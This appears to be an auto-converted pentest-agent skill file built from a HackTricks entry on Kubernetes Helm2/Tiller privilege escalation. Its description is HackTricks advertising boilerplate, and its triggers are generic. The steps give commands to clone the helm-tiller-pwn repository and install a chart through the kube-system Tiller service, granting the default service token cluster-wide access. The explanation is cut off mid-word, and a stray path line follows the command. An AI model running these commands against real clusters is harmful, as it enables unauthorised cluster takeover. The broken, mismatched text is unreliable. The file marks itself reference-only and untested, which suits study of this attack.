---
id: challenge-basic-information-a4415e
name: Basic Information
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: pwn
triggers: [basic information, general, unknown, basic, information]
tools: [nmap, git]
artifacts: [.yaml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-2c1d1e06ab5b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Basic Information

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-2c1d1e06ab5b.json` (`TECH-02F49B22C3020BD2`)
**Source validation:** `imported`

## When to use

- Basic Information
- general
- Unknown

## Steps

### 1. Privilege Escalation

By default Helm2 was installed in the namespace kube-system with high privileges, so if you find the service and has access to it, this could allow you to escalate privileges. All you need to do is to install a package like this one: https://github.com/Ruil1n/helm-tiller-pwn that will give the default service token access to everything in the whole cluster. In http://rui0.cn/archives/1573 you have the explanation of the attack, but basically, if you read the files clusterrole.yaml and clusterrol

```bash
git clone https://github.com/Ruil1n/helm-tiller-pwn
helm --host tiller-deploy.kube-system:44134 install --name pwnchart helm-tiller-pwn
/pwnchart
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
